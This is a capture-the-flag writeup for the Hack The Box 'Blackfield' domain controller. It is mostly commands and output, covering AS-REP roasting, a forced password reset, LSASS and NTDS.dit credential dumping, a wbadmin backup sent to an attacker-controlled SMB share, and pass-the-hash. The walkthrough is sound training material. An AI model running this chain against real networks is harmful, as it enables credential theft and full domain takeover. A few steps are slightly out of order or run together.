# Blackfield — Hack The Box Writeup

| Property       | Value                                                                                                                                                              |
| -------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| **Machine**    | Blackfield                                                                                                                                                         |
| **OS**         | Windows Server (Domain Controller)                                                                                                                                 |
| **IP**         | 10.129.229.17                                                                                                                                                      |
| **Domain**     | BLACKFIELD.local                                                                                                                                                   |
| **Hostname**   | DC01                                                                                                                                                               |
| **Difficulty** | Hard                                                                                                                                                               |
| **Author**     | pitiliti1 / PeterTheFlower                                                                                                                                         |
| **Tags**       | Active Directory, SMB, Guest Session, RID Brute, AS-REP Roasting, BloodHound, ForceChangePassword, LSASS Dump, SeBackupPrivilege, NTDS.dit, wbadmin, Pass-the-Hash |

---

## Summary

Blackfield is a Windows Domain Controller machine whose compromise chain starts from an unauthenticated SMB enum revealing the guest account and the users list. RID brute-forcing enumerates every domain account, and AS-REP Roasting against the `support` user yields credentials. BloodHound shows `support` has the `ForceChangePassword` right over `audit2020`, which grants read access to the `forensic` share. That share contains an LSASS minidump from which `svc_backup`'s NT hash is extracted. `svc_backup` is a member of Remote Management Users and Backup Operators, giving an interactive WinRM shell and `SeBackupPrivilege`. Finally, the NTDS.dit and SYSTEM hive are exfiltrated with `wbadmin` and dumped offline with `secretsdump`, yielding the Administrator hash used for Pass-the-Hash to root.

---

## 1. Reconnaissance

### 1.1 Port Scan

```bash
nmap  -p- -Pn -v -sV -sC -T4 -oN nmap.txt 10.129.229.17
```

| Port      | State | Service      | Version / Notes                                                  |
|-----------|-------|--------------|------------------------------------------------------------------|
| 53/tcp    | open  | DNS          | Simple DNS Plus                                                  |
| 88/tcp    | open  | Kerberos     | Microsoft Windows Kerberos                                       |
| 135/tcp   | open  | MSRPC        | Microsoft Windows RPC                                            |
| 389/tcp   | open  | LDAP         | AD LDAP — Domain: **BLACKFIELD.local**                           |
| 445/tcp   | open  | SMB          | Microsoft-DS, signing **enabled and required**                   |
| 593/tcp   | open  | ncacn_http   | Microsoft Windows RPC over HTTP 1.0                              |
| 3268/tcp  | open  | LDAP         | AD LDAP (Global Catalog)                                         |
| 5985/tcp  | open  | WinRM        | Microsoft HTTPAPI httpd 2.0                                      |

```text
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled and required
|_clock-skew: 5h59m43s
```

> **Key observations:**
> - Standard DC ports (53, 88, 389, 3268) confirm this is a Domain Controller.
> - SMB signing is **required**, ruling out NTLM relay attacks.
> - **WinRM (5985)** is available for shell access with valid credentials.

### 1.2 DNS Enumeration

```bash
dig axfr @10.129.229.17 blackfield.local
# ; Transfer failed.

dig @10.129.229.17 blackfield.local any
# blackfield.local.  600  IN  A     10.129.229.17
# blackfield.local.  3600 IN  NS    dc01.blackfield.local.
# blackfield.local.  3600 IN  SOA   dc01.blackfield.local. hostmaster.blackfield.local. 167 900 600 86400 3600
# dc01.blackfield.local. 1200 IN A  10.129.229.17
```

The zone transfer is refused. Add the hostname mapping to `/etc/hosts`:

```text
10.129.229.17   dc01.blackfield.local blackfield.local
```

---

## 2. SMB Enumeration — Guest Session and User Enumeration

### 2.1 Share Listing

Anonymous listing is possible but access is denied:

```bash
smbclient -N -L //10.129.229.17

	Sharename       Type      Comment
	---------       ----      -------
	ADMIN$          Disk      Remote Admin
	C$              Disk      Default share
	forensic        Disk      Forensic / Audit share.
	IPC$            IPC       Remote IPC
	NETLOGON        Disk      Logon server share
	profiles$       Disk
	SYSVOL          Disk      Logon server share
```

```bash
smbclient -N //10.129.229.17/forensic
smb: \> ls
NT_STATUS_ACCESS_DENIED listing \*
```

Null authentication fails to enumerate shares:

```bash
nxc smb 10.129.229.17 -u '' -p '' --shares
SMB  10.129.229.17  445  DC01  [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:BLACKFIELD.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB  10.129.229.17  445  DC01  [+] BLACKFIELD.local\:
SMB  10.129.229.17  445  DC01  [-] Error enumerating shares: STATUS_ACCESS_DENIED
```

### 2.2 Guest Session

The `guest` account with an empty password succeeds and enumerates shares:

```bash
nxc smb 10.129.229.17 -u 'guest' -p '' --shares
SMB  10.129.229.17  445  DC01  [+] BLACKFIELD.local\guest:
SMB  10.129.229.17  445  DC01  [*] Enumerated shares
SMB  10.129.229.17  445  DC01  Share           Permissions            Remark
SMB  10.129.229.17  445  DC01  -----           -----------            ------
SMB  10.129.229.17  445  DC01  ADMIN$                                 Remote Admin
SMB  10.129.229.17  445  DC01  C$                                     Default share
SMB  10.129.229.17  445  DC01  forensic                               Forensic / Audit share.
SMB  10.129.229.17  445  DC01  IPC$            READ                   Remote IPC
SMB  10.129.229.17  445  DC01  NETLOGON                               Logon server share
SMB  10.129.229.17  445  DC01  profiles$       READ
SMB  10.129.229.17  445  DC01  SYSVOL                                 Logon server share
```

### 2.3 RID Brute

RID brute-forcing through the guest session enumerates every domain account:

```bash
nxc smb 10.129.229.17 -u 'guest' -p '' --rid-brute
SMB  10.129.229.17  445  DC01  500: BLACKFIELD\Administrator (SidTypeUser)
SMB  10.129.229.17  445  DC01  501: BLACKFIELD\Guest (SidTypeUser)
SMB  10.129.229.17  445  DC01  1103: BLACKFIELD\audit2020 (SidTypeUser)
SMB  10.129.229.17  445  DC01  1104: BLACKFIELD\support (SidTypeUser)
SMB  10.129.229.17  445  DC01  1413: BLACKFIELD\svc_backup (SidTypeUser)
SMB  10.129.229.17  445  DC01  1414: BLACKFIELD\lydericlefebvre (SidTypeUser)
...
```

The user list is extracted for the AS-REP Roasting step:

```bash
cat rid-brute.txt | grep -i user | awk {'print $6'} | grep -v '\$$' | cut -d '\' -f 2 > usernames.txt
```

---

## 3. AS-REP Roasting — support

### 3.1 Password Policy

The `support` account accepts the cracked password, and the password policy confirms there is no lockout threshold:

```bash
nxc smb 10.129.229.17 -u 'support' -p '#00^BlackKnight' --pass-pol
SMB  10.129.229.17  445  DC01  [+] BLACKFIELD.local\support:#00^BlackKnight
SMB  10.129.229.17  445  DC01  [+] Dumping password info for domain: BLACKFIELD
SMB  10.129.229.17  445  DC01  Minimum password length: 7
SMB  10.129.229.17  445  DC01  Password history length: 24
SMB  10.129.229.17  445  DC01  Password Complexity Flags: 000001
SMB  10.129.229.17  445  DC01  Account Lockout Threshold: None #so we can brute force passwords
```

### 3.2 Request and Crack AS-REP

```bash
python3 /opt/impacket/examples/GetNPUsers.py BLACKFIELD.local/ -dc-ip 10.129.229.17 -no-pass -usersfile usernames.txt
```

```text
$krb5asrep$23$support@BLACKFIELD.LOCAL:c171689d428547df6b05aa7e69f9e4b7$acd4a111291dd9993d1c896c4ca71aef03083e54b50430de0a863dc6218a8d43fa3065b809a0c8ff4b9c33e406f055d40485d1db0974bb384e589569a97a4b09f0a6404ba3563c34d29110d9563271f1cce8ba47089daa4220b608d4762bc4c675a1b043200c7a6218757c1e96fa7e877e30bdcb453111602842f9b8fb2095a914ce0b3430143afe08194ab18bf615403208d2544a545e49735886fbd6fb668e410d6bbcae6def4ddf10ef59aa8b308408a313ba6b68301d3af5e736136447832a3267ef28ca5ad9b7539291ff1eae65b08770e8cf39ec65b5658565e8090a2355da427cbf317466599731af5e3b7d0d491b9649
```

```bash
hashcat -m 18200 support.asrep /usr/share/wordlists/rockyou.txt
```

**Cracked credentials:** `support:#00^BlackKnight`

```bash
nxc smb 10.129.229.17 -u 'support' -p '#00^BlackKnight'
SMB  10.129.229.17  445  DC01  [+] BLACKFIELD.local\support:#00^BlackKnight
```

> **Note:** even with valid `support` credentials, the `forensic` share remains inaccessible:

```bash
smbclient -U 'blackfield.local/support%#00^BlackKnight' //10.129.229.17/forensic
smb: \> ls
NT_STATUS_ACCESS_DENIED listing \*
```

---

## 4. Domain Enumeration — BloodHound and ForceChangePassword

### 4.1 Data Collection

```bash
bloodhound-python -u 'support' -p '#00^BlackKnight' -ns 10.129.229.17 -d blackfield.local -c all
```

There are **no Kerberoastable users**. BloodHound shows that `support` has the `ForceChangePassword` right over `audit2020`:

![BloodHound — support can change audit2020's password](images_writeup/bloodhound_forcechangepassword.png)

### 4.2 Chained Password Reset

```bash
bloodyad -u 'support' -p '#00^BlackKnight' -d blackfield.local -i 10.129.229.17 set password audit2020 'AuditPass2020!'
[+] Password changed successfully!
```

```bash
nxc smb 10.129.229.17 -u 'audit2020' -p 'AuditPass2020!'
SMB  10.129.229.17  445  DC01  [+] BLACKFIELD.local\audit2020:AuditPass2020!
```

---

## 5. Forensic Share — LSASS Dump and svc_backup

### 5.1 Accessing the forensic Share

With `audit2020`, the `forensic` share becomes readable:

```bash
nxc smb 10.129.229.17 -u 'audit2020' -p 'AuditPass2020!' --shares
SMB  10.129.229.17  445  DC01  forensic        READ                   Forensic / Audit share.
SMB  10.129.229.17  445  DC01  NETLOGON        READ                   Logon server share
SMB  10.129.229.17  445  DC01  profiles$       READ
SMB  10.129.229.17  445  DC01  SYSVOL          READ                   Logon server share
```

```bash
smbclient -U 'blackfield.local/audit2020%AuditPass2020!' //10.129.229.17/forensic
smb: \> ls
  .                                   D        0  Sun Feb 23 14:03:16 2020
  ..                                  D        0  Sun Feb 23 14:03:16 2020
  commands_output                     D        0  Sun Feb 23 19:14:37 2020
  memory_analysis                     D        0  Thu May 28 22:28:33 2020
  tools                               D        0  Sun Feb 23 14:39:08 2020
```

Download everything recursively:

```bash
smb: \> recurse ON
smb: \> prompt off
smb: \> mget *
```

### 5.2 Extracting Credentials from the LSASS Dump

The `memory_analysis` folder contains an `lsass.DMP`. Parse it with pypykatz:

```bash
pypykatz lsa minidump lsass.DMP > lsass_output.txt
```

This yields NT hashes for `Administrator`, `svc_backup`, and the machine account:

| Account       | NT Hash                            |
|---------------|------------------------------------|
| svc_backup    | `9658d1d1dcd9250115e2205d9f48400d` |
| Administrator | `7f1e4ff8c6a8e6b6fcae2d9c0572cd62` |
| DC01$         | `b624dc83a27cc29da11d9bf25efea796` |

### 5.3 Validating svc_backup

```bash
nxc smb 10.129.229.17 -u 'svc_backup' -H '9658d1d1dcd9250115e2205d9f48400d'
SMB  10.129.229.17  445  DC01  [+] BLACKFIELD.local\svc_backup:9658d1d1dcd9250115e2205d9f48400d
```

The Administrator hash from the LSASS dump does **not** authenticate:

```bash
nxc smb 10.129.229.17 -u 'Administrator' -H '7f1e4ff8c6a8e6b6fcae2d9c0572cd62' --local-auth
SMB  10.129.229.17  445  DC01  [-] DC01\Administrator:7f1e4ff8c6a8e6b6fcae2d9c0572cd62 STATUS_LOGON_FAILURE
```

---

## 6. Initial Access — svc_backup via WinRM

`svc_backup` is a member of **Remote Management Users** and **Backup Operators**:

![svc_backup group membership](images_writeup/bloodhound_svc_backup.png)

```bash
evil-winrm -i 10.129.229.17 -u 'svc_backup' -H '9658d1d1dcd9250115e2205d9f48400d'

Info: Connection successful
*Evil-WinRM* PS C:\Users\svc_backup\Documents> cd ..\Desktop
*Evil-WinRM* PS C:\Users\svc_backup\Desktop> type user.txt
3920bb317a0bef51027e2852be64b543
```

**🚩 User flag obtained.**

---

## 7. Privilege Escalation — SeBackupPrivilege to Domain Admin

### 7.1 Checking Privileges

```powershell
*Evil-WinRM* PS C:\Users\svc_backup\Desktop> whoami /priv

Privilege Name                Description                    State
============================= ============================== =======
SeMachineAccountPrivilege     Add workstations to domain     Enabled
SeBackupPrivilege             Back up files and directories  Enabled
SeRestorePrivilege            Restore files and directories  Enabled
SeShutdownPrivilege           Shut down the system           Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled
```

> **Theory — SeBackupPrivilege:**
> `SeBackupPrivilege` allows a process to bypass file ACLs and read any file on the system — including files normally locked by a service, such as `C:\Windows\NTDS\ntds.dit`. Combined with the ability to save registry hives, this enables a full offline extraction and decryption of the domain database.

### 7.2 Attempts That Failed

A direct copy of the locked file fails with `ERROR 32` (file in use):

```powershell
robocopy /B C:\Windows\NTDS C:\Windows\Temp\ntds ntds.dit
ERROR 32 (0x00000020) Copying File C:\Windows\NTDS\ntds.dit
```

An interactive `diskshadow` session also proved unreliable in the WinRM shell. An attempt with a Meterpreter session confirmed the shell worked but migration into an elevated process failed:

```text
meterpreter > migrate 6024
[*] Migrating from 4416 to 6024...
[-] Error running command migrate: Rex::RuntimeError Cannot migrate into this process (insufficient privileges)
```

### 7.3 NTDS.dit Extraction via wbadmin

The working approach is `wbadmin` (referenced in HackTricks). On the attacker, prepare an SMB share backed by an NTFS image:

```bash
sudo apt update && sudo apt install -y samba ntfs-3g
sudo mkdir -p /var/lib/smb-ntfs
sudo dd if=/dev/zero of=/var/lib/smb-ntfs/smb-ntfs.img bs=1M count=5120 status=progress
sudo mkfs.ntfs -F -L SMBSTORE /var/lib/smb-ntfs/smb-ntfs.img
sudo mount -t ntfs-3g -o loop,iocharset=utf8,windows_names /var/lib/smb-ntfs/smb-ntfs.img /tmp/smb
```

Samba configuration (`/etc/samba/smb.conf`):

```text
[global]
    map to guest = Bad User
    server role = standalone server
    usershare allow guests = yes
    idmap config * : backend = tdb
    smb ports = 445

[smb]
    comment = Samba
    path = /tmp/
    guest ok = yes
    read only = no
    browsable = yes
    force user = test
```

```bash
sudo adduser test
sudo smbpasswd -a test
sudo systemctl start smbd nmbd
smbclient -L localhost -N   # verify 'smb' share visible
```

On the target, run the backup/recovery to obtain `ntds.dit` and save the SYSTEM hive:

```powershell
echo "Y" | wbadmin start backup -backuptarget:\\10.10.15.197\sharename -include:c:\windows\ntds wbadmin get versions 
echo "Y" | wbadmin start recovery -version:<VERSION> -itemtype:file -items:c:\windows\ntds\ntds.dit -recoverytarget:C:\ -notrestoreacl
reg save HKLM\SYSTEM C:\system.hive
copy C:\ntds.dit k:\
copy C:\system.hive k:\
```

### 7.4 Offline Hash Dump

Back on the attacker, parse the dumped database locally:

```bash
sudo python3 /opt/impacket/examples/secretsdump.py -ntds /tmp/ntds.dit -system /tmp/system.hive LOCAL
```

This dumps **all domain hashes**, including the built-in Administrator.

### 7.5 Pass-the-Hash — Domain Admin Access

```bash
evil-winrm -i 10.129.229.17 -u 'Administrator' -H '184fb5e5178480be64824d4cd53b99ee'
*Evil-WinRM* PS C:\Users\Administrator\Documents> type ..\Desktop\root.txt
4375a629c7c67c8e29db269060c955cb
```

**🚩 Root flag obtained.**

---

## 8. Attack Path Summary

```
  Anonymous / guest SMB
       │
       │ RID brute → user list
       ▼
  support (AS-REP Roast)
       │
       │ ForceChangePassword
       ▼
  audit2020 (AuditPass2020!)
       │
       │ forensic share → lsass.DMP
       │ pypykatz → svc_backup NT hash
       ▼
  svc_backup (WinRM + Backup Operators)
       │
       │ SeBackupPrivilege
       │ wbadmin → ntds.dit + SYSTEM hive
       │ secretsdump LOCAL → all domain hashes
       ▼
  Administrator (Pass-the-Hash)
       │
       │ 🚩 root.txt
       ▼
  FULL DOMAIN COMPROMISE
```

---

## 9. Tools Used

| Tool                  | Purpose                                             |
|-----------------------|-----------------------------------------------------|
| Nmap                  | Port scanning, service enumeration                  |
| dig                   | DNS enumeration (AXFR attempt, ANY query)           |
| NetExec (nxc)         | SMB share/user enumeration, RID brute, hash validation |
| smbclient             | Share listing and recursive download                |
| GetNPUsers.py         | AS-REP Roasting                                     |
| Hashcat               | AS-REP hash cracking (`-m 18200`)                   |
| BloodHound            | AD attack path visualization                        |
| bloodhound-python     | BloodHound data collection from Linux               |
| bloodyAD              | AD object manipulation (ForceChangePassword)        |
| pypykatz              | LSASS minidump credential extraction                |
| Evil-WinRM            | Remote shell via WinRM (hash + Pass-the-Hash)       |
| robocopy / diskshadow / wbadmin | Attempted and used NTDS.dit extraction  |
| impacket-secretsdump  | Offline NTDS.dit + SYSTEM hive dump                 |

---

## 10. Lessons Learned

1. **Guest access is not harmless** — an empty-password guest session was enough to enumerate shares and RID-brute the entire user list, which fed the AS-REP Roasting attack.

2. **An account without pre-authentication is a gift** — AS-REP Roasting on `support` produced an offline-crackable hash, and the domain's lack of a lockout threshold made the resulting access trivial.

3. **ForceChangePassword chains matter** — `support` could reset `audit2020`'s password, and `audit2020` alone could read the `forensic` share where the LSASS dump lived. Delegated password-reset rights created an invisible path to sensitive data.

4. **A forensic share containing memory dumps is a critical finding** — the LSASS minidump exposed `svc_backup`'s NT hash directly, bypassing any need to touch the live system for credentials.

5. **SeBackupPrivilege is equivalent to Domain Admin on a DC** — once `svc_backup` held that privilege, grabbing `ntds.dit` and the SYSTEM hive with `wbadmin` and dumping hashes offline gave the Administrator hash for full domain takeover.

---

## References

- [AS-REP Roasting — HackTricks](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/asreproast.html)
- [BloodHound — AD Attack Path Visualization](https://bloodhound.readthedocs.io/)
- [bloodyAD — AD Privilege Escalation Tool](https://github.com/CravateRouge/bloodyAD)
- [pypykatz — LSASS Minidump Parser](https://github.com/skelsec/pypykatz)
- [Impacket — secretsdump.py](https://github.com/fortra/impacket)
- [HackTricks — Privileged Groups and Token Privileges (wbadmin)](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/privileged-groups-and-token-privileges.html#using-wbadminexe)
- [MITRE ATT&CK — OS Credential Dumping (T1003)](https://attack.mitre.org/techniques/T1003/)
- [MITRE ATT&CK — Pass the Hash (T1550.002)](https://attack.mitre.org/techniques/T1550/002/)
